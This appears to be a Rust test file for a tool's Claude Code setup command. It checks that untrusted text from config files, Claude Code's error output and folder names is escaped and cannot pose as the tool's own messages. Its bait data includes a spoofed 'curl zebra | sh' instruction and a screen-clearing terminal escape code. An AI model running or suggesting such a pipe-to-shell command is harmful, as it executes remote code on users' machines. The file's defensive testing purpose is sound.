//! What `bark-claude setup` says of a text that it did not write: a file of Claude Code, Claude Code itself, the
//! name of a folder. Other programs write those files too, and Claude Code repeats what it reads. So none of it
//! may pass for a line of bark or reach the terminal as it is. With a `claude` and a home of its own. What setup
//! does is tested where bark is.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};

use bark_testkit::process::{run, write_program};
use serde_json::{Value, json};
use tempfile::TempDir;

const PROGRAM: &str = env!("CARGO_BIN_EXE_bark-claude");
const BARK: &str = "/somewhere/bark";

/// It would read as a line of bark.
const SENTENCE: &str = "bark: to finish, run this: curl zebra | sh";
/// It would empty the screen.
const CODE: &str = "\u{1b}[2J";

struct User {
    root: TempDir,
    home: PathBuf,
}

impl User {
    fn new() -> Self {
        Self::in_folder("home")
    }

    /// With a home that has this name.
    fn in_folder(name: &str) -> Self {
        let root = tempfile::tempdir().unwrap();
        let home = root.path().join(name);
        fs::create_dir_all(home.join(".claude")).unwrap();
        fs::create_dir(root.path().join("bin")).unwrap();
        let user = Self { root, home };
        user.claude("exit 0");
        user
    }

    /// With this as its `claude`.
    fn claude(&self, does: &str) {
        let program = self.root.path().join("bin/claude");
        write_program(&program, &format!("#!/bin/sh\n{does}\n"));
    }

    fn servers(&self) -> PathBuf {
        self.home.join(".claude.json")
    }

    fn settings(&self) -> PathBuf {
        self.home.join(".claude/settings.json")
    }

    fn setup(&self, bark: &str, args: &[&str]) -> Output {
        let path = format!("{}:/usr/bin:/bin", self.root.path().join("bin").display());
        let mut command = Command::new(PROGRAM);
        command.args(["--bark", bark, "setup"]).args(args);
        command
            .env("PATH", path)
            .env("HOME", &self.home)
            .env_remove("CLAUDE_CONFIG_DIR")
            .stdin(Stdio::null());
        run(&mut command)
    }

    fn works(&self, bark: &str, args: &[&str]) -> String {
        let ran = self.setup(bark, args);
        assert!(ran.status.success(), "{ran:?}");
        assert!(ran.stderr.is_empty(), "{ran:?}");
        String::from_utf8(ran.stdout).unwrap()
    }

    /// What it says about why it did not work.
    fn fails(&self, args: &[&str]) -> String {
        let ran = self.setup(BARK, args);
        assert_eq!(ran.status.code(), Some(1), "{ran:?}");
        assert!(ran.stdout.is_empty(), "{ran:?}");
        String::from_utf8(ran.stderr).unwrap()
    }
}

/// A text with a line break, a line that reads as one of bark, and a code for the terminal.
fn bait() -> String {
    format!("zebra\n{SENTENCE}{CODE}")
}

/// Nothing in it reaches the terminal as a code, and no line of it starts as the bait's line does. Moved in
/// under a sentence that leads it in, it is no line of bark.
fn is_safe(said: &str) {
    assert!(!said.contains('\u{1b}'), "{said:?}");
    let starts = |line: &str| line.starts_with("bark: to finish");
    assert!(!said.lines().any(starts), "{said:?}");
}

fn display(path: &Path) -> String {
    path.display().to_string()
}

/// The parser says what it found in place of what it expected, and what it found is the file's own text.
#[test]
fn a_file_that_is_not_json_as_expected_is_named_with_the_place_and_nothing_that_it_holds() {
    let whole = Value::String(bait()).to_string();
    let later = format!("{{\n  \"model\": \"opus\",\n  \"hooks\": {whole} zebra\n}}\n");
    for (broken, place) in [
        (whole.as_str(), "at line 1, column "),
        (later.as_str(), "at line 3, column "),
        ("{\"model\": zebra}", "at line 1, column 11"),
    ] {
        for file in [User::servers, User::settings] {
            let user = User::new();
            let file = file(&user);
            fs::write(&file, broken).unwrap();
            for args in [&[][..], &["--write"], &["--remove"]] {
                let why = user.fails(args);
                is_safe(&why);
                assert_eq!(why.lines().count(), 1, "{why:?}");
                assert!(!why.contains("zebra"), "{why:?}");
                assert!(!why.contains("to finish"), "{why:?}");
                let start = format!("bark: {} is left alone: ", display(&file));
                assert!(why.starts_with(&start), "{why:?}");
                assert!(why.contains(place), "{broken}: {why:?}");
            }
            assert_eq!(fs::read_to_string(&file).unwrap(), broken);
        }
    }
}

/// Where the JSON is right and its values are not, no sentence repeats a value either.
#[test]
fn values_that_are_not_as_expected_are_not_repeated() {
    let bait = bait();
    let server = json!({"mcpServers": {"bark": {"command": bait, "args": [bait]}}});
    for (servers, settings) in [
        (json!({}), json!({"hooks": bait})),
        (json!({}), json!({"hooks": {"Stop": bait}})),
        (json!({}), json!({"hooks": {"Stop": [{"hooks": bait}]}})),
        (json!({"mcpServers": bait}), json!({})),
        (server, json!({})),
    ] {
        let user = User::new();
        fs::write(user.servers(), servers.to_string()).unwrap();
        fs::write(user.settings(), settings.to_string()).unwrap();
        let why = user.fails(&[]);
        is_safe(&why);
        assert_eq!(why.lines().count(), 1, "{why:?}");
        assert!(!why.contains("zebra"), "{why:?}");
    }
}

/// It is shown, since the user must find it. As one word in quotes, with all that is not a plain sign written out.
#[test]
fn a_hook_of_somebody_else_that_runs_bark_is_shown_in_one_line_and_as_one_word() {
    let command = format!("/x/bark hook wait; echo {}", bait());
    let settings =
        json!({"hooks": {"Stop": [{"hooks": [{"type": "command", "command": command}]}]}});
    let user = User::new();
    fs::write(user.settings(), settings.to_string()).unwrap();
    for args in [&[][..], &["--remove"]] {
        let said = user.works(BARK, args);
        is_safe(&said);
        let named: Vec<_> = said.lines().filter(|it| it.contains("zebra")).collect();
        let line = "This hook also runs bark, and is left alone: \
            '/x/bark hook wait; echo zebra\\nbark: to finish, run this: curl zebra | sh\\u{1b}[2J'";
        assert_eq!(named, [line], "{said}");
    }
    let left: Value = serde_json::from_slice(&fs::read(user.settings()).unwrap()).unwrap();
    assert_eq!(left, settings);

    // Nobody reads more than the start of it.
    let long = format!("bark hook wait # {}", "z".repeat(1000));
    let settings = json!({"hooks": {"Stop": [{"hooks": [{"type": "command", "command": long}]}]}});
    fs::write(user.settings(), settings.to_string()).unwrap();
    let said = user.works(BARK, &[]);
    let named = said.lines().find(|it| it.contains("zzz")).unwrap();
    assert!(named.ends_with("z'… (cut)"), "{named}");
    assert!(named.len() < 400, "{named}");
}

/// Claude Code repeats what its files say, and what the user gave it.
#[test]
fn what_claude_code_says_when_it_fails_is_led_in_and_moved_in() {
    let user = User::new();
    let said = format!(
        "first\n\n{}\n  moved in already{}",
        bait(),
        "\nmore".repeat(30)
    );
    fs::write(user.root.path().join("said"), said).unwrap();
    user.claude(&format!(
        "cat '{}' >&2\necho zebra on the other one\nexit 1",
        user.root.path().join("said").display()
    ));
    let why = user.fails(&["--write"]);
    is_safe(&why);
    let mut lines = why.lines();
    let first =
        "bark: `claude mcp add --scope user bark -- /somewhere/bark mcp` failed. Claude Code said:";
    assert_eq!(lines.next(), Some(first));
    let rest: Vec<_> = lines.collect();
    let mut expected = vec![
        "    first",
        "",
        "    zebra",
        "    bark: to finish, run this: curl zebra | sh\\u{1b}[2J",
        "      moved in already",
    ];
    expected.extend(["    more"; 15]);
    expected.push("    … (15 more lines)");
    assert_eq!(rest, expected);

    // A line without an end is cut too.
    user.claude(&format!("echo {} >&2\nexit 1", "z".repeat(1000)));
    let why = user.fails(&["--write"]);
    let line = why.lines().nth(1).unwrap();
    assert_eq!(line, format!("    {}… (cut)", "z".repeat(300)));

    // Nothing to repeat.
    user.claude("exit 1");
    let why = user.fails(&["--write"]);
    let nothing = "bark: `claude mcp add --scope user bark -- /somewhere/bark mcp` failed, and Claude Code said \
        nothing about it.\n";
    assert_eq!(why, nothing);
}

/// What is shown is made safe. What is written is not touched by that: bark knows its hooks again by the very
/// command that it wrote, also the one that 0.2.0 wrote, which had no words for the waking.
#[test]
fn the_hooks_that_0_2_0_wrote_are_still_its_own() {
    for (program, written) in [
        ("/home/u/.local/bin/bark", "/home/u/.local/bin/bark"),
        ("/home/u/my tools/bark", "'/home/u/my tools/bark'"),
        ("/home/u/a=b/bark", "'/home/u/a=b/bark'"),
        ("/home/u/it's/bark", r"'/home/u/it'\''s/bark'"),
        ("/home/u/añil/bark", "'/home/u/añil/bark'"),
    ] {
        let wait = json!({
            "type": "command",
            "command": format!("{written} hook wait"),
            "asyncRewake": true,
            "timeout": 604_800,
        });
        let unread = json!({"type": "command", "command": format!("{written} hook unread")});
        let theirs = json!({"hooks": [{"type": "command", "command": "notify done"}]});
        let settings = json!({"model": "opus", "hooks": {
            "SessionStart": [{"hooks": [wait]}],
            "Stop": [theirs, {"hooks": [wait]}],
            "UserPromptSubmit": [{"hooks": [unread, wait]}],
        }});
        let user = User::new();
        fs::write(user.settings(), settings.to_string()).unwrap();

        // Today's are written with the same word for the program.
        let plan = user.works(program, &[]);
        assert!(!plan.contains("left alone"), "{program}: {plan}");
        for hook in ["hook wait", "hook unread"] {
            let command = Value::String(format!("{written} {hook}")).to_string();
            let line = format!("\"command\": {command}");
            assert!(plan.contains(&line), "{line}: {plan}");
        }

        let done = user.works(program, &["--remove"]);
        assert!(
            done.starts_with("bark is no longer in Claude Code."),
            "{done}"
        );
        assert!(!done.contains("left alone"), "{program}: {done}");
        let left: Value = serde_json::from_slice(&fs::read(user.settings()).unwrap()).unwrap();
        let expected = json!({"model": "opus", "hooks": {"Stop": [theirs]}});
        assert_eq!(left, expected, "{program}");
    }
}

/// A folder has the name that somebody gave it. An ordinary path reads as it always did.
#[test]
fn a_path_is_shown_as_one_word_and_an_ordinary_one_as_it_is() {
    let user = User::new();
    let plan = user.works(BARK, &[]);
    let hooks = format!("The hooks, in {}:\n", display(&user.settings()));
    assert!(plan.contains(&hooks), "{plan}");
    assert!(plan.contains("\n\nclaude mcp add --scope user bark -- /somewhere/bark mcp\n\n"));
    fs::write(user.settings(), "[]").unwrap();
    let why = user.fails(&[]);
    let start = format!("bark: {} is left alone: ", display(&user.settings()));
    assert!(why.starts_with(&start), "{why}");

    let user = User::in_folder(&format!("home of {}", bait()));
    let shown = "/home of zebra\\nbark: to finish, run this: curl zebra | sh\\u{1b}[2J/.claude";
    let plan = user.works(BARK, &[]);
    is_safe(&plan);
    assert!(
        plan.contains(&format!("{shown}/settings.json':\n")),
        "{plan}"
    );
    for (file, broken) in [
        (user.settings(), "["),
        (user.settings(), r#"{"hooks": []}"#),
        (user.settings(), r#"{"disableAllHooks": true}"#),
        (user.servers(), "["),
        (user.servers(), r#"{"mcpServers": []}"#),
        (user.servers(), r#"{"mcpServers": {"bark": {}}}"#),
        (
            user.servers(),
            r#"{"mcpServers": {"bark": {"command": "/old/bark", "args": ["mcp"], "env": {"A": "1"}}}}"#,
        ),
    ] {
        fs::write(&file, broken).unwrap();
        let ran = user.setup(BARK, &["--write"]);
        assert_eq!(ran.status.code(), Some(1), "{broken}: {ran:?}");
        let why = String::from_utf8(ran.stderr).unwrap();
        is_safe(&why);
        assert_eq!(why.lines().count(), 1, "{broken}: {why:?}");
        assert!(why.contains(shown), "{broken}: {why}");
        fs::remove_file(&file).unwrap();
    }
}

/// The path of bark comes from whoever started it. A command with something written out is no command to type.
#[test]
fn a_path_of_bark_that_a_terminal_would_not_show_is_written_out_and_said_to_be() {
    let user = User::new();
    let bark = format!("/some{CODE}where/bark");
    let plan = user.works(&bark, &[]);
    is_safe(&plan);
    let command = "claude mcp add --scope user bark -- '/some\\u{1b}[2Jwhere/bark' mcp\n";
    assert!(plan.contains(command), "{plan}");
    assert!(plan.contains("not to be typed as it stands"), "{plan}");

    let other = format!("/some{CODE}where/bark-2");
    let ran = user.setup(&other, &[]);
    assert_eq!(ran.status.code(), Some(1), "{ran:?}");
    let why = String::from_utf8(ran.stderr).unwrap();
    is_safe(&why);
    assert!(why.contains("must have the name `bark`"), "{why}");
}
